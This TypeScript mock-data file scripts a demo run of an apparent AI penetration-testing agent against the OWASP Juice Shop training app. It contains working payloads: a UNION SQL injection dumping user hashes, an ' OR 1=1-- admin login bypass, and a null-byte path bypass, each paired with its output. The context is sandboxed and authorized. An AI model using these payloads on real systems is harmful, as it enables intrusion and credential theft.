// Deterministic mock engagement, replayed on a timer. Used when no control
// plane is reachable (NEXT_PUBLIC_API_URL unset, or the SSE connection fails in
// local dev) and by the public /demo route, which forces this source so a
// landing visitor can watch a realistic run without a backend and without
// spending a cent of model budget on a real engagement.
//
// The scripted target is OWASP Juice Shop (bkimminich/juice-shop), the standard
// deliberately-vulnerable app, so the transcript shows real, recognisable
// exploits (search SQLi, SQLi auth bypass, the /ftp poison-null-byte read)
// against a well-known target rather than an invented one.
//
// The emitted objects are exactly EngagementEvent, the same shape the SSE
// gateway pushes, so nothing downstream can tell the difference. Tool results
// carry the full structured shapes the harness emits (cmd / stdout for
// run_shell, method / url / status / body for http_request), so the live
// console shows the real commands and output, not a bare "done".

import type { EngagementEvent } from "./events";

let seq = 0;
function id(): string {
  seq += 1;
  return `172390000${String(seq).padStart(4, "0")}-0`;
}
function at(offsetMs: number): string {
  return new Date(Date.UTC(2026, 8, 30, 12, 0, 0) + offsetMs).toISOString();
}

// The in-cluster service the engine attacks, exactly as the real deploy names
// it (fmtHost trims this to "target:3000" for the glance tiles, full host in
// the Scope tab).
const TARGET_HOST = "target.engagement-7f3a2b.svc.cluster.local:3000";

// One scripted run against OWASP Juice Shop. Ordered; the driver walks it with
// gaps roughly proportional to real timing, compressed for the demo.
export const MOCK_SCRIPT: { after: number; ev: Omit<EngagementEvent, "id"> }[] =
  [
    {
      after: 0,
      ev: {
        type: "phase",
        ts: at(0),
        data: {
          stage: "provisioning",
          summary: "Sandbox up, egress default-deny applied.",
        },
      },
    },
    {
      after: 900,
      ev: {
        type: "phase",
        ts: at(2000),
        data: {
          stage: "deploying",
          summary: "docker run bkimminich/juice-shop: Express listening on :3000.",
          host: TARGET_HOST,
          ports: [3000],
        },
      },
    },
    {
      after: 1600,
      ev: {
        type: "phase",
        ts: at(6000),
        data: {
          stage: "attacking",
          summary: "Scope allowlist locked, engine started.",
          reasoning:
            "One HTTP port exposed. I fingerprint it before touching anything, so I know what I am attacking rather than guessing.",
          host: TARGET_HOST,
          ports: [3000],
        },
      },
    },
    {
      after: 700,
      ev: {
        type: "tool_call",
        ts: at(7000),
        data: {
          id: "call_01",
          name: "run_shell",
          args: { cmd: "nmap -sV -p 3000 target" },
        },
      },
    },
    {
      after: 1400,
      ev: {
        type: "tool_result",
        ts: at(8400),
        data: {
          id: "call_01",
          name: "run_shell",
          is_error: false,
          cmd: "nmap -sV -p 3000 target",
          exit_code: 0,
          stdout:
            "Starting Nmap 7.94 ( https://nmap.org )\n" +
            "Nmap scan report for target (10.42.0.17)\n" +
            "PORT     STATE SERVICE VERSION\n" +
            "3000/tcp open  http    Node.js Express framework\n" +
            "Service detection performed. 1 port scanned.",
          stderr: "",
        },
      },
    },
    {
      after: 600,
      ev: {
        type: "tool_call",
        ts: at(9000),
        data: {
          id: "call_02",
          name: "http_request",
          args: { method: "GET", url: "http://target:3000/" },
        },
      },
    },
    {
      after: 800,
      ev: {
        type: "tool_result",
        ts: at(9800),
        data: {
          id: "call_02",
          name: "http_request",
          is_error: false,
          method: "GET",
          url: "http://target:3000/",
          status: 200,
          headers: {
            "content-type": "text/html; charset=utf-8",
            "x-powered-by": "Express",
            "access-control-allow-origin": "*",
            "x-recruiting": "/#/jobs",
            "x-frame-options": "SAMEORIGIN",
          },
          body:
            "<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n" +
            "  <title>OWASP Juice Shop</title>\n" +
            "  <meta name=\"description\" content=\"Probably the most modern and sophisticated insecure web application\">\n" +
            "  <app-root></app-root>\n</head>",
          truncated: true,
        },
      },
    },
    {
      after: 500,
      ev: {
        type: "phase",
        ts: at(10300),
        data: {
          stage: "attacking",
          reasoning:
            "Angular SPA over a REST API, server header leaks Express. This is OWASP Juice Shop. The product search endpoint is the classic unsanitised SQL sink, so I probe /rest/products/search first.",
        },
      },
    },
    {
      after: 400,
      ev: {
        type: "cost",
        ts: at(10700),
        data: {
          usd: 0.38,
          tokens: 44210,
          tool_calls: 2,
          caps: { usd: 5, tokens: 2000000, tool_calls: 400 },
          turn: { usd: 0.38, tokens: 44210 },
        },
      },
    },
    {
      after: 700,
      ev: {
        type: "tool_call",
        ts: at(11400),
        data: {
          id: "call_03",
          name: "http_request",
          args: {
            method: "GET",
            url: "http://target:3000/rest/products/search?q=apple",
          },
        },
      },
    },
    {
      after: 900,
      ev: {
        type: "tool_result",
        ts: at(12300),
        data: {
          id: "call_03",
          name: "http_request",
          is_error: false,
          method: "GET",
          url: "http://target:3000/rest/products/search?q=apple",
          status: 200,
          headers: { "content-type": "application/json; charset=utf-8" },
          body:
            '{"status":"success","data":[' +
            '{"id":1,"name":"Apple Juice (1000ml)","description":"The all-time classic.","price":1.99},' +
            '{"id":24,"name":"Apple Pomace","description":"Finest pressings of apples.","price":0.89}]}',
        },
      },
    },
    {
      after: 800,
      ev: {
        type: "tool_call",
        ts: at(13100),
        data: {
          id: "call_04",
          name: "http_request",
          args: {
            method: "GET",
            url: "http://target:3000/rest/products/search?q=qwert'))--",
          },
        },
      },
    },
    {
      after: 900,
      ev: {
        type: "tool_result",
        ts: at(14000),
        data: {
          id: "call_04",
          name: "http_request",
          is_error: false,
          method: "GET",
          url: "http://target:3000/rest/products/search?q=qwert'))--",
          status: 500,
          headers: { "content-type": "application/json; charset=utf-8" },
          body:
            '{"error":{"message":"SQLITE_ERROR: near \\")\\": syntax error",' +
            '"stack":"Error: SQLITE_ERROR: near \\")\\": syntax error\\n' +
            "    at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:25)\"}}",
          truncated: true,
        },
      },
    },
    {
      after: 600,
      ev: {
        type: "phase",
        ts: at(14600),
        data: {
          stage: "attacking",
          reasoning:
            "The SQLite error confirms q is concatenated straight into the query. I close the two parens, UNION onto it, and select from the Users table to pull credentials.",
        },
      },
    },
    {
      after: 800,
      ev: {
        type: "tool_call",
        ts: at(15400),
        data: {
          id: "call_05",
          name: "http_request",
          args: {
            method: "GET",
            url:
              "http://target:3000/rest/products/search?q=qwert')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--",
          },
        },
      },
    },
    {
      after: 1000,
      ev: {
        type: "tool_result",
        ts: at(16400),
        data: {
          id: "call_05",
          name: "http_request",
          is_error: false,
          method: "GET",
          url:
            "http://target:3000/rest/products/search?q=qwert')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--",
          status: 200,
          headers: { "content-type": "application/json; charset=utf-8" },
          body:
            '{"status":"success","data":[' +
            '{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500","price":"4"},' +
            '{"id":2,"name":"jim@juice-sh.op","description":"e541ca7ecf72b8d1286474fc613e5e45","price":"4"},' +
            '{"id":3,"name":"bender@juice-sh.op","description":"0c36e517e3fa95aabf1bbffc6744a4ef","price":"4"}]}',
          truncated: true,
        },
      },
    },
    {
      after: 300,
      ev: {
        type: "finding",
        ts: at(16700),
        data: {
          id: "F-001",
          severity: "critical",
          title: "UNION-based SQL injection in /rest/products/search",
          evidence:
            "The q parameter is concatenated into the query unsanitised. A UNION SELECT against the Users table returned every user's email and MD5 password hash, including admin@juice-sh.op.",
          repro:
            "GET /rest/products/search?q=qwert')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--",
        },
      },
    },
    {
      after: 900,
      ev: {
        type: "tool_call",
        ts: at(17600),
        data: {
          id: "call_06",
          name: "http_request",
          args: {
            method: "POST",
            url: "http://target:3000/rest/user/login",
            body: '{"email":"\' OR 1=1--","password":""}',
          },
        },
      },
    },
    {
      after: 800,
      ev: {
        type: "tool_result",
        ts: at(18400),
        data: {
          id: "call_06",
          name: "http_request",
          is_error: false,
          method: "POST",
          url: "http://target:3000/rest/user/login",
          status: 200,
          headers: { "content-type": "application/json; charset=utf-8" },
          body:
            '{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIn19.c2ln",' +
            '"bid":1,"umail":"admin@juice-sh.op"}}',
          truncated: true,
        },
      },
    },
    {
      after: 300,
      ev: {
        type: "finding",
        ts: at(18700),
        data: {
          id: "F-002",
          severity: "critical",
          title: "SQL injection auth bypass logs in as administrator",
          evidence:
            "Posting the email ' OR 1=1-- with an empty password returns a valid JWT for admin@juice-sh.op (user id 1), granting a full admin session with no credentials.",
          repro:
            "POST /rest/user/login  {\"email\":\"' OR 1=1--\",\"password\":\"\"}  returns an authentication token for user 1.",
        },
      },
    },
    {
      after: 600,
      ev: {
        type: "cost",
        ts: at(19300),
        data: {
          usd: 1.14,
          tokens: 128600,
          tool_calls: 6,
          caps: { usd: 5, tokens: 2000000, tool_calls: 400 },
          turn: { usd: 0.76, tokens: 84390 },
        },
      },
    },
    {
      after: 900,
      ev: {
        type: "tool_call",
        ts: at(20200),
        data: {
          id: "call_07",
          name: "http_request",
          args: {
            method: "GET",
            url: "http://target:3000/ftp/package.json.bak%2500.md",
          },
        },
      },
    },
    {
      after: 800,
      ev: {
        type: "tool_result",
        ts: at(21000),
        data: {
          id: "call_07",
          name: "http_request",
          is_error: false,
          method: "GET",
          url: "http://target:3000/ftp/package.json.bak%2500.md",
          status: 200,
          headers: { "content-type": "application/octet-stream" },
          body:
            "{\n" +
            '  "name": "juice-shop",\n' +
            '  "version": "15.3.0",\n' +
            '  "description": "Probably the most modern and sophisticated insecure web application",\n' +
            '  "private": true,\n' +
            '  "dependencies": { "express": "4.19.2", "sequelize": "6.37.3" }',
          truncated: true,
        },
      },
    },
    {
      after: 300,
      ev: {
        type: "finding",
        ts: at(21300),
        data: {
          id: "F-003",
          severity: "high",
          title: "Improper access control on /ftp via poison null byte",
          evidence:
            "The /ftp handler only allows .md/.pdf, but a %2500.md poison null byte bypasses the check and serves package.json.bak, leaking dependency versions and server internals.",
          repro: "GET /ftp/package.json.bak%2500.md returns the backup file with HTTP 200.",
        },
      },
    },
    {
      after: 500,
      ev: {
        type: "finding",
        ts: at(21800),
        data: {
          id: "F-004",
          severity: "medium",
          title: "Security misconfiguration: framework fingerprint leaked, no CSP",
          evidence:
            "Responses carry X-Powered-By: Express and set no Content-Security-Policy, making framework fingerprinting and client-side injection easier.",
          repro: "Any response includes the X-Powered-By header and omits Content-Security-Policy.",
        },
      },
    },
    {
      after: 600,
      ev: {
        type: "cost",
        ts: at(22400),
        data: {
          usd: 1.63,
          tokens: 181900,
          tool_calls: 7,
          caps: { usd: 5, tokens: 2000000, tool_calls: 400 },
          turn: { usd: 0.49, tokens: 53300 },
        },
      },
    },
    {
      after: 1200,
      ev: {
        type: "phase",
        ts: at(23600),
        data: {
          stage: "completed",
          summary:
            "Engine finished: 4 findings (2 critical, 1 high, 1 medium), budget within caps.",
        },
      },
    },
  ];

export interface MockHandle {
  cancel: () => void;
}

// Drive the script through a callback with realistic gaps. Returns a handle so
// the caller can cancel on unmount.
export function driveMockStream(
  onEvent: (ev: EngagementEvent) => void,
  opts: { speed?: number } = {},
): MockHandle {
  const speed = opts.speed ?? 1;
  const timers: ReturnType<typeof setTimeout>[] = [];
  let elapsed = 0;
  for (const step of MOCK_SCRIPT) {
    elapsed += step.after;
    const t = setTimeout(() => {
      onEvent({ ...step.ev, id: id() } as EngagementEvent);
    }, elapsed / speed);
    timers.push(t);
  }
  return {
    cancel: () => {
      for (const t of timers) clearTimeout(t);
    },
  };
}
